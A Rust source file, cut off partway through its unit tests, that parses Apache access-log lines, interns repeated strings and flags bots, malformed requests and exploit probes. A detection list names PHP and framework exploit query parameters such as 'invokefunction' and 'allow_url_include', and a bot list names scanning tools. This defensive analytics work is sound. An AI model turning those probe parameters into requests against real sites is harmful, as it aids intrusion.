use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::net::IpAddr;
use std::sync::Arc;

use chrono::{DateTime, FixedOffset, NaiveDate, TimeZone, Utc};

const MAX_GEN_ENTRIES_PER_FIELD: usize = 16_384;
const MAX_GEN_BYTES_PER_FIELD: usize = 2 * 1024 * 1024;
const MAX_INTERN_STR_LEN: usize = 256;

#[derive(Debug, Clone, Copy)]
pub enum InternField {
    Ip,
    Path,
    Referer,
    Misc,
}

#[derive(Default)]
struct GenPool {
    current: HashSet<Arc<str>>,
    prev: HashSet<Arc<str>>,
    current_bytes: usize,
}

impl GenPool {
    fn intern(&mut self, s: &str) -> Arc<str> {
        if s.len() > MAX_INTERN_STR_LEN {
            return Arc::from(s);
        }
        if let Some(existing) = self.current.get(s) {
            return Arc::clone(existing);
        }
        let arc = if let Some(from_prev) = self.prev.get(s) {
            Arc::clone(from_prev)
        } else {
            Arc::from(s)
        };
        if self.current.len() >= MAX_GEN_ENTRIES_PER_FIELD
            || self.current_bytes + s.len() > MAX_GEN_BYTES_PER_FIELD
        {
            self.prev = std::mem::take(&mut self.current);
            self.current_bytes = 0;
        }
        self.current_bytes += s.len();
        self.current.insert(Arc::clone(&arc));
        arc
    }

    fn retain_shared(&mut self) {
        self.current.retain(|arc| Arc::strong_count(arc) > 1);
        self.prev.retain(|arc| Arc::strong_count(arc) > 1);
        self.current_bytes = self.current.iter().map(|s| s.len()).sum();
    }
}

#[derive(Default)]
struct UaGenPool {
    current: HashMap<Arc<str>, bool>,
    prev: HashMap<Arc<str>, bool>,
    current_bytes: usize,
}

impl UaGenPool {
    fn intern_with_bot(&mut self, s: &str) -> (Arc<str>, bool) {
        if s.len() > MAX_INTERN_STR_LEN {
            let verdict = looks_like_bot(s);
            return (Arc::from(s), verdict);
        }
        if let Some((k, &verdict)) = self.current.get_key_value(s) {
            return (Arc::clone(k), verdict);
        }
        let (arc, verdict) = if let Some((k, &v)) = self.prev.get_key_value(s) {
            (Arc::clone(k), v)
        } else {
            let v = looks_like_bot(s);
            (Arc::from(s), v)
        };
        if self.current.len() >= MAX_GEN_ENTRIES_PER_FIELD
            || self.current_bytes + s.len() > MAX_GEN_BYTES_PER_FIELD
        {
            self.prev = std::mem::take(&mut self.current);
            self.current_bytes = 0;
        }
        self.current_bytes += s.len();
        self.current.insert(Arc::clone(&arc), verdict);
        (arc, verdict)
    }

    fn retain_shared(&mut self) {
        self.current.retain(|k, _| Arc::strong_count(k) > 1);
        self.prev.retain(|k, _| Arc::strong_count(k) > 1);
        self.current_bytes = self.current.keys().map(|s| s.len()).sum();
    }
}

/// Persistent two-generation byte-bounded per-field string interner + inline User-Agent bot
/// classifier so repeated User-Agents, hostnames, client IPs, paths, and referrers share
/// `Arc<str>` allocations without unbounded memory growth or thrashing `clear()` cliffs.
#[derive(Default)]
pub struct StringInterner {
    ips: GenPool,
    paths: GenPool,
    referers: GenPool,
    misc: GenPool,
    user_agents: UaGenPool,
}

impl StringInterner {
    #[cfg(test)]
    pub fn new() -> Self {
        Self::default()
    }

    pub fn intern_field(&mut self, field: InternField, s: &str) -> Arc<str> {
        let pool = match field {
            InternField::Ip => &mut self.ips,
            InternField::Path => &mut self.paths,
            InternField::Referer => &mut self.referers,
            InternField::Misc => &mut self.misc,
        };
        pool.intern(s)
    }

    pub fn intern_ua_with_bot(&mut self, ua: &str) -> (Arc<str>, bool) {
        self.user_agents.intern_with_bot(ua)
    }

    /// Evicts interned strings no longer referenced outside the interner pools (`strong_count == 1`).
    pub fn retain_shared(&mut self) {
        self.ips.retain_shared();
        self.paths.retain_shared();
        self.referers.retain_shared();
        self.misc.retain_shared();
        self.user_agents.retain_shared();
    }
}

fn intern_or_arc(
    interner: &mut Option<&mut StringInterner>,
    field: InternField,
    s: &str,
) -> Arc<str> {
    match interner {
        Some(pool) => pool.intern_field(field, s),
        None => Arc::from(s),
    }
}

/// A single parsed Apache/httpd access log entry.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LogEntry {
    pub vhost: Option<Arc<str>>,
    pub ip: Arc<str>,
    pub timestamp: DateTime<Utc>,
    pub method: &'static str,
    pub path: Arc<str>,
    pub status: u16,
    pub is_bot: bool,
    pub is_http10: bool,
    pub has_probe_query: bool,
    pub bytes: u64,
    pub referer: Option<Arc<str>>,
    pub user_agent: Option<Arc<str>>,
    pub campaign: Option<Arc<str>>,
}

/// Parses a line in Apache Combined, Common, or VHost Combined format:
///
/// - Common:
///   `203.0.113.10 - - [13/Dec/2026:10:15:30 -0500] "GET /index.html HTTP/1.1" 200 4096`
/// - Combined:
///   `203.0.113.10 - - [13/Dec/2026:10:15:30 -0500] "GET /index.html HTTP/1.1" 200 4096 "https://example.com/" "Mozilla/5.0 ..."`
/// - VHost Combined:
///   `example.com:443 203.0.113.10 - - [13/Dec/2026:10:15:30 -0500] "GET /index.html HTTP/1.1" 200 4096 "-" "curl/8.4.0"`
#[allow(dead_code)]
pub fn parse_line(line: &str) -> Option<LogEntry> {
    parse_line_inner(line, &mut None)
}

/// Parses an Apache log line while deduplicating repeated string fields through `interner`.
pub fn parse_line_interned(line: &str, interner: &mut StringInterner) -> Option<LogEntry> {
    parse_line_inner(line, &mut Some(interner))
}

fn parse_line_inner(line: &str, interner: &mut Option<&mut StringInterner>) -> Option<LogEntry> {
    let trimmed = line.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return None;
    }

    // Locate the `[timestamp]` bracket (must follow whitespace and parse as an Apache
    // timestamp so IPv6-literal vhosts like `[2001:db8::1]:443` do not confuse framing).
    let (prefix, timestamp, after_ts) = extract_timestamp(trimmed)?;

    let mut p = prefix.split_whitespace();
    let t0 = p.next()?;
    let t1 = p.next()?;
    let _t2 = p.next()?;
    let t3 = p.next();
    // Distinguish `ip ident user` (even when `%u` Basic-Auth username contains spaces!)
    // from `vhost ip ident user`: if `t0` parses as an IP literal, there is no `%v` column.
    let (vhost, ip) = if t0.parse::<IpAddr>().is_ok() {
        (None, intern_or_arc(interner, InternField::Ip, t0))
    } else if t3.is_some() {
        if t1.parse::<IpAddr>().is_ok() || (t1 != "-" && p.next().is_none()) {
            (
                Some(intern_or_arc(interner, InternField::Misc, t0)),
                intern_or_arc(interner, InternField::Ip, t1),
            )
        } else if t1 == "-" {
            (None, intern_or_arc(interner, InternField::Ip, t0))
        } else {
            return None;
        }
    } else {
        // 3 tokens where `t0` is a resolved hostname (`HostnameLookups On`)
        (None, intern_or_arc(interner, InternField::Ip, t0))
    };

    // Request string: `"METHOD /target HTTP/1.1"`
    let (request_str, after_req) = parse_quoted(after_ts)?;
    let req = classify_request_line(request_str);
    let path = intern_or_arc(interner, InternField::Path, req.path.as_ref());
    let campaign = req
        .campaign
        .as_deref()
        .map(|c| intern_or_arc(interner, InternField::Misc, c));

    // Status code and response byte count (`status == "-"` on aborted sockets maps to 408)
    let after_req = after_req.trim_start();
    let mut parts = after_req.split_whitespace();
    let status_str = parts.next()?;
    let bytes_str = parts.next()?;

    let status: u16 = if status_str == "-" {
        408
    } else {
        let code: u16 = status_str.parse().ok()?;
        if !(100..=599).contains(&code) {
            return None;
        }
        code
    };
    let bytes: u64 = if bytes_str == "-" {
        0
    } else {
        bytes_str.parse().ok()?
    };

    // Advance past status and bytes (and any unquoted custom `%D`/`%T` tokens) to inspect optional Referer & User-Agent
    let after_status = after_req[status_str.len()..].trim_start();
    let mut after_bytes = after_status[bytes_str.len()..].trim_start();
    if !after_bytes.is_empty() && !after_bytes.starts_with('"') {
        let ab_bytes = after_bytes.as_bytes();
        if let Some(q_idx) = after_bytes.find('"')
            && q_idx > 0
            && ab_bytes[q_idx - 1].is_ascii_whitespace()
        {
            after_bytes = &after_bytes[q_idx..];
        }
    }

    let (referer, after_ref) = if after_bytes.starts_with('"') {
        match parse_quoted(after_bytes) {
            Some((r, rem)) => (
                non_dash_str(r).map(|s| intern_or_arc(interner, InternField::Referer, s)),
                rem.trim_start(),
            ),
            None => (None, ""),
        }
    } else {
        (None, "")
    };

    let has_ua_field = after_ref.starts_with('"');
    let (user_agent, ua_is_bot) = if has_ua_field {
        match parse_quoted(after_ref).and_then(|(ua, _)| non_dash_str(ua)) {
            Some(s) => match interner.as_mut() {
                Some(pool) => {
                    let (arc, bot) = pool.intern_ua_with_bot(s);
                    (Some(arc), bot)
                }
                None => (Some(Arc::from(s)), looks_like_bot(s)),
            },
            None => (None, false),
        }
    } else {
        (None, false)
    };
    let missing_combined_ua =
        has_ua_field && user_agent.is_none() && !matches!(req.method, "(empty)" | "PRI");
    let is_bot = req.malformed_or_fuzzed || missing_combined_ua || ua_is_bot;

    Some(LogEntry {
        vhost,
        ip,
        timestamp,
        method: req.method,
        path,
        status,
        is_bot,
        is_http10: req.is_http10,
        has_probe_query: req.has_probe_query,
        bytes,
        referer,
        user_agent,
        campaign,
    })
}

const MAX_TS_LEN: usize = 64;

fn extract_timestamp(line: &str) -> Option<(&str, DateTime<Utc>, &str)> {
    let bytes = line.as_bytes();
    let mut search_from = 0;
    while let Some(rel_open) = line[search_from..].find('[') {
        let open = search_from + rel_open;
        if open > 0 && bytes[open - 1].is_ascii_whitespace() {
            let rest = &line[open + 1..];
            let window_end = rest.len().min(MAX_TS_LEN);
            if let Some(close) = rest.as_bytes()[..window_end]
                .iter()
                .position(|&b| b == b']')
            {
                let ts_str = &rest[..close];
                if let Some(ts) = parse_apache_timestamp(ts_str) {
                    let prefix = line[..open].trim();
                    let after_ts = rest[close + 1..].trim_start();
                    return Some((prefix, ts, after_ts));
                }
            }
        }
        search_from = open + 1;
    }
    None
}

/// Parses Apache timestamp format like `13/Dec/2026:10:15:30 -0500` using a zero-allocation
/// fixed-width fast path before falling back to `chrono` format parsing.
fn parse_apache_timestamp(s: &str) -> Option<DateTime<Utc>> {
    let b = s.as_bytes();
    if b.len() == 26
        && b[2] == b'/'
        && b[6] == b'/'
        && b[11] == b':'
        && b[14] == b':'
        && b[17] == b':'
        && b[20] == b' '
        && matches!(b[21], b'+' | b'-')
    {
        let day = parse_2digits(b[0], b[1])? as u32;
        let month = match &b[3..6] {
            b"Jan" => 1,
            b"Feb" => 2,
            b"Mar" => 3,
            b"Apr" => 4,
            b"May" => 5,
            b"Jun" => 6,
            b"Jul" => 7,
            b"Aug" => 8,
            b"Sep" => 9,
            b"Oct" => 10,
            b"Nov" => 11,
            b"Dec" => 12,
            _ => 0,
        };
        if month > 0 {
            let year =
                (parse_2digits(b[7], b[8])? as i32) * 100 + (parse_2digits(b[9], b[10])? as i32);
            let hour = parse_2digits(b[12], b[13])? as u32;
            let min = parse_2digits(b[15], b[16])? as u32;
            let sec = parse_2digits(b[18], b[19])? as u32;
            let tz_h = parse_2digits(b[22], b[23])? as i32;
            let tz_m = parse_2digits(b[24], b[25])? as i32;
            if tz_h <= 23 && tz_m <= 59 {
                let tz_secs = (tz_h * 3600 + tz_m * 60) * if b[21] == b'-' { -1 } else { 1 };
                if let Some(offset) = FixedOffset::east_opt(tz_secs)
                    && let Some(nd) = NaiveDate::from_ymd_opt(year, month, day)
                    && let Some(ndt) = nd.and_hms_opt(hour, min, sec)
                    && let Some(dt) = offset.from_local_datetime(&ndt).single()
                {
                    return Some(dt.with_timezone(&Utc));
                }
            }
        }
    }
    DateTime::parse_from_str(s, "%d/%b/%Y:%H:%M:%S %z")
        .ok()
        .map(|dt| dt.with_timezone(&Utc))
}

#[inline]
fn parse_2digits(hi: u8, lo: u8) -> Option<u8> {
    if hi.is_ascii_digit() && lo.is_ascii_digit() {
        Some((hi - b'0') * 10 + (lo - b'0'))
    } else {
        None
    }
}

/// Extracts a double-quoted field, handling `\"` escapes, and returns `(inner, remainder)`.
fn parse_quoted(s: &str) -> Option<(&str, &str)> {
    let bytes = s.as_bytes();
    if bytes.first().copied() != Some(b'"') {
        return None;
    }

    let mut i = 1;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' => {
                // Skip escaped character
                i += 2;
            }
            b'"' => {
                return Some((&s[1..i], &s[i + 1..]));
            }
            _ => {
                i += 1;
            }
        }
    }
    None
}

struct RequestClassification<'a> {
    method: &'static str,
    path: Cow<'a, str>,
    campaign: Option<String>,
    malformed_or_fuzzed: bool,
    is_http10: bool,
    has_probe_query: bool,
}

/// Classifies the `%r` request field into standard HTTP methods, empty/timeout
/// placeholders, non-standard/fuzzed HTTP verbs, or malformed non-HTTP payloads
/// (such as raw TLS handshakes, Stratum JSON-RPC probes, or banner checks).
fn classify_request_line(req: &str) -> RequestClassification<'_> {
    let trimmed = req.trim();
    if trimmed.is_empty() || trimmed == "-" {
        return RequestClassification {
            method: "(empty)",
            path: Cow::Borrowed("(empty)"),
            campaign: None,
            malformed_or_fuzzed: false,
            is_http10: false,
            has_probe_query: false,
        };
    }
    if matches!(trimmed, "\\n" | "\\r" | "\\r\\n") {
        return RequestClassification {
            method: "(empty)",
            path: Cow::Borrowed("(empty)"),
            campaign: None,
            malformed_or_fuzzed: true,
            is_http10: false,
            has_probe_query: false,
        };
    }

    let Some((raw_method, rest_after_method)) = trimmed.split_once(char::is_whitespace) else {
        // Single-token payload with no target (e.g. `\x16\x03\x01...`, `LEAKIX`, JSON blob)
        return RequestClassification {
            method: "(malformed)",
            path: Cow::Borrowed("(malformed)"),
            campaign: None,
            malformed_or_fuzzed: true,
            is_http10: false,
            has_probe_query: false,
        };
    };
    let rest_trimmed = rest_after_method.trim_start();
    if rest_trimmed.is_empty() {
        return RequestClassification {
            method: "(malformed)",
            path: Cow::Borrowed("(malformed)"),
            campaign: None,
            malformed_or_fuzzed: true,
            is_http10: false,
            has_probe_query: false,
        };
    }

    // Split optional trailing `HTTP/x.y` protocol token from the end so targets containing
    // unencoded spaces (e.g. `"GET /docs/my file.pdf HTTP/1.1"`) still parse cleanly.
    let (raw_target, proto, valid_http_proto) =
        if let Some((before_proto, cand_proto)) = rest_trimmed.rsplit_once(char::is_whitespace) {
            let p = cand_proto.trim_start();
            let is_proto = p.strip_prefix("HTTP/").is_some_and(|ver| {
                !ver.is_empty() && ver.bytes().all(|b| b.is_ascii_digit() || b == b'.')
            });
            if is_proto {
                (before_proto.trim_end(), Some(p), true)
            } else {
                (rest_trimmed, None, false)
            }
        } else {
            (rest_trimmed, None, false)
        };

    if let Some(std_method) = standard_http_method(raw_method) {
        let is_http09_get = std_method == "GET"
            && proto.is_none()
            && raw_target.starts_with('/')
            && !raw_target.contains(char::is_whitespace);
        if (valid_http_proto && is_plausible_request_target(std_method, raw_target))
            || is_http09_get
        {
            let is_http10 = is_http09_get || matches!(proto, Some("HTTP/1.0") | Some("HTTP/0.9"));
            let has_probe_query = has_cms_or_exploit_query(raw_target);
            let campaign = if has_probe_query {
                None
            } else {
                extract_campaign_tag(raw_target)
            };
            return RequestClassification {
                method: std_method,
                path: normalize_path(raw_target),
                campaign,
                malformed_or_fuzzed: false,
                is_http10,
                has_probe_query,
            };
        }
        return RequestClassification {
            method: "(malformed)",
            path: Cow::Borrowed("(malformed)"),
            campaign: None,
            malformed_or_fuzzed: true,
            is_http10: false,
            has_probe_query: false,
        };
    }

    // Check for well-formed HTTP framing (`VERB /target HTTP/x.y`) with an unfamiliar/fuzzed verb
    let looks_like_custom_verb = (1..=32).contains(&raw_method.len())
        && raw_method
            .bytes()
            .all(|b| b.is_ascii_uppercase() || b == b'-');

    if looks_like_custom_verb
        && valid_http_proto
        && is_plausible_request_target(raw_method, raw_target)
    {
        return RequestClassification {
            method: "(other)",
            path: normalize_path(raw_target),
            campaign: None,
            malformed_or_fuzzed: true,
            is_http10: matches!(proto, Some("HTTP/1.0") | Some("HTTP/0.9")),
            has_probe_query: has_cms_or_exploit_query(raw_target),
        };
    }

    RequestClassification {
        method: "(malformed)",
        path: Cow::Borrowed("(malformed)"),
        campaign: None,
        malformed_or_fuzzed: true,
        is_http10: false,
        has_probe_query: false,
    }
}

/// Extracts optional zero-cookie campaign attribution tags (`?utm_source=...`, `?utm_medium=...`,
/// `?utm_campaign=...`, `?ref=...`, or `?via=...`) before query strings are stripped from `path`.
fn extract_campaign_tag(raw_target: &str) -> Option<String> {
    let (_, query_and_frag) = raw_target.split_once('?')?;
    let query = query_and_frag.split('#').next().unwrap_or(query_and_frag);
    if query.is_empty() {
        return None;
    }

    let mut utm_source: Option<String> = None;
    let mut utm_medium: Option<String> = None;
    let mut utm_campaign: Option<String> = None;
    let mut ref_tag: Option<String> = None;

    for pair in query.split('&') {
        let Some((raw_k, v)) = pair.split_once('=') else {
            continue;
        };
        if v.is_empty() {
            continue;
        }
        let k = raw_k.strip_prefix("amp;").unwrap_or(raw_k);
        if k.eq_ignore_ascii_case("utm_source") {
            utm_source = sanitize_campaign_token(v);
        } else if k.eq_ignore_ascii_case("utm_medium") {
            utm_medium = sanitize_campaign_token(v);
        } else if k.eq_ignore_ascii_case("utm_campaign") {
            utm_campaign = sanitize_campaign_token(v);
        } else if k.eq_ignore_ascii_case("ref") || k.eq_ignore_ascii_case("via") {
            ref_tag = sanitize_campaign_token(v);
        }
    }

    if utm_source.is_some() || utm_campaign.is_some() || utm_medium.is_some() {
        let mut label = utm_source
            .or_else(|| utm_medium.take())
            .unwrap_or_else(|| "(campaign)".to_string());
        if let Some(med) = utm_medium {
            label.push_str(" / ");
            label.push_str(&med);
        }
        if let Some(camp) = utm_campaign {
            label.push_str(" (");
            label.push_str(&camp);
            label.push(')');
        }
        return Some(label);
    }

    ref_tag.map(|r| format!("ref: {}", r))
}

fn sanitize_campaign_token(raw: &str) -> Option<String> {
    let decoded = decode_query_component(raw);
    let trimmed = decoded.trim();
    if trimmed.is_empty() || trimmed.len() > 64 {
        return None;
    }
    let mut out = String::with_capacity(trimmed.len());
    for ch in trimmed.chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_' | '.' | ' ') {
            out.push(ch);
        } else {
            return None;
        }
    }
    let clean = out.trim();
    if clean.is_empty() {
        None
    } else {
        Some(clean.to_string())
    }
}

fn decode_query_component(raw: &str) -> String {
    let bytes = raw.as_bytes();
    if !bytes.contains(&b'%') && !bytes.contains(&b'+') {
        return raw.to_string();
    }
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'+' {
            out.push(b' ');
            i += 1;
        } else if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(hi), Some(lo)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2]))
        {
            out.push((hi << 4) | lo);
            i += 3;
        } else {
            out.push(bytes[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn contains_ascii_ci(haystack: &str, needle_lower: &[u8]) -> bool {
    let hb = haystack.as_bytes();
    let nlen = needle_lower.len();
    if nlen == 0 || hb.len() < nlen {
        return false;
    }
    hb.windows(nlen)
        .any(|w| w.eq_ignore_ascii_case(needle_lower))
}

/// Detects CMS catalog-scraper and PHP/framework exploit query parameters before
/// `normalize_path` strips the query string (e.g. WooCommerce `?post_type=product`,
/// WordPress `?rest_route=/wp/v2/users` / `?wp2s_...`, ThinkPHP `invokefunction`, Xdebug).
fn has_cms_or_exploit_query(raw_target: &str) -> bool {
    let Some((_, query_and_frag)) = raw_target.split_once('?') else {
        return false;
    };
    let query = query_and_frag.split('#').next().unwrap_or(query_and_frag);
    if query.is_empty() {
        return false;
    }
    const PROBE_QUERY_TOKENS: &[&[u8]] = &[
        b"post_type=",
        b"rest_route=",
        b"wp2s_",
        b"xdebug_session",
        b"invokefunction",
        b"allow_url_include",
        b"auto_prepend_file",
    ];
    PROBE_QUERY_TOKENS
        .iter()
        .any(|tok| contains_ascii_ci(query, tok))
}

fn strip_http_scheme(s: &str) -> Option<&str> {
    let bytes = s.as_bytes();
    if bytes
        .get(..8)
        .is_some_and(|b| b.eq_ignore_ascii_case(b"https://"))
    {
        Some(&s[8..])
    } else if bytes
        .get(..7)
        .is_some_and(|b| b.eq_ignore_ascii_case(b"http://"))
    {
        Some(&s[7..])
    } else {
        None
    }
}

fn is_plausible_request_target(method: &str, target: &str) -> bool {
    if target.starts_with('/') || target == "*" || strip_http_scheme(target).is_some() {
        return true;
    }
    if method == "CONNECT" && target.contains(':') && !target.starts_with(':') {
        return true;
    }
    false
}

/// Standard IANA HTTP, WebDAV, DeltaV, CalDAV/CardDAV, CDN, and HTTP/2 preface methods.
fn standard_http_method(method: &str) -> Option<&'static str> {
    Some(match method {
        "GET" => "GET",
        "HEAD" => "HEAD",
        "POST" => "POST",
        "PUT" => "PUT",
        "DELETE" => "DELETE",
        "CONNECT" => "CONNECT",
        "OPTIONS" => "OPTIONS",
        "TRACE" => "TRACE",
        "PATCH" => "PATCH",
        "PRI" => "PRI",
        "PROPFIND" => "PROPFIND",
        "PROPPATCH" => "PROPPATCH",
        "MKCOL" => "MKCOL",
        "COPY" => "COPY",
        "MOVE" => "MOVE",
        "LOCK" => "LOCK",
        "UNLOCK" => "UNLOCK",
        "REPORT" => "REPORT",
        "MKCALENDAR" => "MKCALENDAR",
        "ACL" => "ACL",
        "SEARCH" => "SEARCH",
        "PURGE" => "PURGE",
        "LINK" => "LINK",
        "UNLINK" => "UNLINK",
        "VERSION-CONTROL" => "VERSION-CONTROL",
        "CHECKOUT" => "CHECKOUT",
        "CHECKIN" => "CHECKIN",
        "UNCHECKOUT" => "UNCHECKOUT",
        "MKWORKSPACE" => "MKWORKSPACE",
        "UPDATE" => "UPDATE",
        "LABEL" => "LABEL",
        "MERGE" => "MERGE",
        "BASELINE-CONTROL" => "BASELINE-CONTROL",
        "MKACTIVITY" => "MKACTIVITY",
        "ORDERPATCH" => "ORDERPATCH",
        "BIND" => "BIND",
        "REBIND" => "REBIND",
        "UNBIND" => "UNBIND",
        _ => return None,
    })
}

/// Validates and normalizes a configured or UI-submitted URL path for "Won't Fix" ignore
/// matching (ensuring a leading `/`, stripping query/fragment, and rejecting empty, oversized,
/// or control-character strings).
pub fn normalize_ignore_path(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 1024 || trimmed.chars().any(|c| c.is_control()) {
        return None;
    }
    let with_slash = if trimmed.starts_with('/') || strip_http_scheme(trimmed).is_some() {
        trimmed.to_string()
    } else {
        format!("/{}", trimmed)
    };
    let norm = normalize_path(&with_slash).into_owned();
    if norm.starts_with('/') {
        Some(norm)
    } else {
        None
    }
}

/// Normalizes request targets by extracting the path from absolute-form URIs,
/// stripping query strings and fragments, decoding `%2e` dot escapes, and collapsing
/// redundant slashes and `/./` segments so scanner evasion paths normalize consistently.
fn normalize_path(target: &str) -> Cow<'_, str> {
    let path_part = if let Some(rest) = strip_http_scheme(target) {
        match rest.find(['/', '?', '#']) {
            Some(idx) if rest.as_bytes()[idx] == b'/' => &rest[idx..],
            _ => "/",
        }
    } else {
        target
    };

    let without_query = path_part.split('?').next().unwrap_or(path_part);
    let raw = without_query.split('#').next().unwrap_or(without_query);
    if raw.is_empty() {
        return Cow::Borrowed("/");
    }
    if raw == "*" {
        return Cow::Borrowed("*");
    }

    if !raw.contains("//") && !raw.contains("/.") && !raw.as_bytes().contains(&b'%') {
        return Cow::Borrowed(raw);
    }

    let mut decoded = String::with_capacity(raw.len());
    let bytes = raw.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && bytes[i + 1] == b'2'
            && (bytes[i + 2] == b'e' || bytes[i + 2] == b'E')
        {
            decoded.push('.');
            i += 3;
        } else if let Some(ch) = raw[i..].chars().next() {
            decoded.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }

    // Single-pass collapse of consecutive `/` and `/./` dot segments
    let mut collapsed = String::with_capacity(decoded.len());
    for seg in decoded.split('/') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        collapsed.push('/');
        collapsed.push_str(seg);
    }
    if collapsed.is_empty()
        || (decoded.ends_with('/') && !decoded.ends_with("/.") && !collapsed.ends_with('/'))
    {
        collapsed.push('/');
    }

    Cow::Owned(collapsed)
}

fn non_dash_str(s: &str) -> Option<&str> {
    let trimmed = s.trim();
    if trimmed.is_empty() || trimmed == "-" {
        None
    } else {
        Some(trimmed)
    }
}

/// Lightweight heuristic for flagging crawlers, monitors, and CLI clients.
pub fn looks_like_bot(ua: &str) -> bool {
    let lower = ua.to_ascii_lowercase();
    if has_bot_token(&lower) {
        return true;
    }
    const BOT_MARKERS: &[&str] = &[
        "crawler",
        "spiders",
        "spider/",
        "spider;",
        "spider)",
        "slurp",
        "bingpreview",
        "baiduspider",
        "sogou web spider",
        "bytespider",
        "yandeximages",
        "yandexaccessibility",
        "yandexmetrika",
        "yandexrenderresources",
        "googleother",
        "google-inspectiontool",
        "mediapartners-google",
        "adsbot-google",
        "storebot-google",
        "chatgpt-user",
        "oai-searchbot",
        "perplexity-user",
        "claude-user",
        "claude-web",
        "ahrefs",
        "semrush",
        "anthropic",
        "meta-webindexer",
        "meta-externalagent",
        "meta-externalfetcher",
        "facebookexternalhit",
        "facebot",
        "whatsapp/",
        "ia_archiver",
        "feedfetcher",
        "curl/",
        "libcurl/",
        "wget/",
        "python-requests",
        "python-httpx",
        "httpx/",
        "python-urllib",
        "botocore/",
        "boto3/",
        "go-http-client",
        "okhttp/",
        "axios/",
        "node-fetch",
        "undici",
        "aiohttp/",
        "apache-httpclient",
        "guzzlehttp/",
        "java/",
        "postmanruntime",
        "insomnia/",
        "libwww-perl",
        "scrapy",
        "httrack",
        "headlesschrome",
        "phantomjs",
        "puppeteer",
        "playwright",
        "selenium",
        "chrome-lighthouse",
        "gtmetrix",
        "mozlila/",
        "builtwith",
        "dataprovider",
        "nmap",
        "zgrab",
        "masscan",
        "censys",
        "shodan",
        "leakix",
        "nuclei",
        "nikto",
        "sqlmap",
        "palo alto networks",
        "expanse",
        "nessus",
        "qualys",
        "uptimerobot",
        "uptime-kuma",
        "uptime/",
        "better uptime",
        "uptimia",
        "pingdom",
        "site24x7",
        "statuscake",
        "datadog",
        "nagios",
        "zabbix",
    ];
    BOT_MARKERS.iter().any(|marker| lower.contains(marker))
}

/// Matches `bot` when it ends at a non-alphabetic boundary (e.g. `Googlebot/2.1`,
/// `GPTBot`, `bot.html`) while avoiding false positives such as `Cubot`, `Abbot`, `Talbot`, or `Roboto`.
fn has_bot_token(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    let mut search_from = 0;
    while let Some(rel) = lower[search_from..].find("bot") {
        let idx = search_from + rel;
        let end = idx + 3;
        let boundary_after = bytes.get(end).is_none_or(|b| !b.is_ascii_alphabetic());
        let prefix = &lower[..end];
        if boundary_after
            && !prefix.ends_with("cubot")
            && !prefix.ends_with("abbot")
            && !prefix.ends_with("talbot")
        {
            return true;
        }
        search_from = end;
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_combined_log_line() {
        let line = r#"203.0.113.42 - frank [13/Dec/2026:14:22:05 -0500] "GET /blog/rust-logs?page=2 HTTP/1.1" 200 14820 "https://example.org/blog" "Mozilla/5.0 (X11; Linux x86_64) Firefox/132.0""#;
        let entry = parse_line(line).expect("should parse combined line");

        assert_eq!(entry.vhost, None);
        assert_eq!(entry.ip.as_ref(), "203.0.113.42");
        assert_eq!(entry.method, "GET");
        assert_eq!(entry.path.as_ref(), "/blog/rust-logs");
        assert_eq!(entry.status, 200);
        assert_eq!(entry.bytes, 14820);
        assert_eq!(entry.referer.as_deref(), Some("https://example.org/blog"));
        assert!(!entry.is_bot);
    }

    #[test]
    fn parses_vhost_combined_including_ipv6_literal_vhost_and_bot() {
        let line = r#"www.example.com:443 198.51.100.7 - - [13/Dec/2026:15:00:00 +0000] "GET /robots.txt HTTP/2.0" 404 - "-" "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)""#;
        let entry = parse_line(line).expect("should parse vhost line");

        assert_eq!(entry.vhost.as_deref(), Some("www.example.com:443"));
        assert_eq!(entry.ip.as_ref(), "198.51.100.7");
        assert_eq!(entry.status, 404);
        assert_eq!(entry.bytes, 0);
        assert_eq!(entry.referer, None);
        assert!(entry.is_bot);

        let ipv6_vhost = r#"[2001:db8::1]:443 203.0.113.10 - - [13/Dec/2026:15:01:00 +0000] "GET /status HTTP/2.0" 200 64 "-" "Mozilla/5.0 Firefox/132.0""#;
        let entry_v6 = parse_line(ipv6_vhost).expect("should parse bracketed IPv6 vhost");
        assert_eq!(entry_v6.vhost.as_deref(), Some("[2001:db8::1]:443"));
        assert_eq!(entry_v6.ip.as_ref(), "203.0.113.10");
        assert_eq!(entry_v6.path.as_ref(), "/status");
    }

    #[test]
    fn parses_common_log_line_with_ipv6() {
        let line =
            r#"2001:db8::1 - - [13/Dec/2026:12:00:00 +0000] "POST /api/login HTTP/1.1" 401 128"#;
        let entry = parse_line(line).expect("should parse common line");

        assert_eq!(entry.ip.as_ref(), "2001:db8::1");
        assert_eq!(entry.method, "POST");
        assert_eq!(entry.path.as_ref(), "/api/login");
        assert_eq!(entry.status, 401);
        assert_eq!(entry.bytes, 128);
        assert_eq!(entry.referer, None);
        assert_eq!(entry.user_agent, None);
    }

    #[test]
    fn skips_malformed_lines() {
        assert!(parse_line("").is_none());
        assert!(parse_line("not a valid apache log line").is_none());
        assert!(parse_line("[Sun Dec 13 12:00:00 2026] [error] something failed").is_none());
    }

    #[test]
    fn bot_heuristic_avoids_device_name_false_positives() {
        assert!(looks_like_bot(
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
        ));
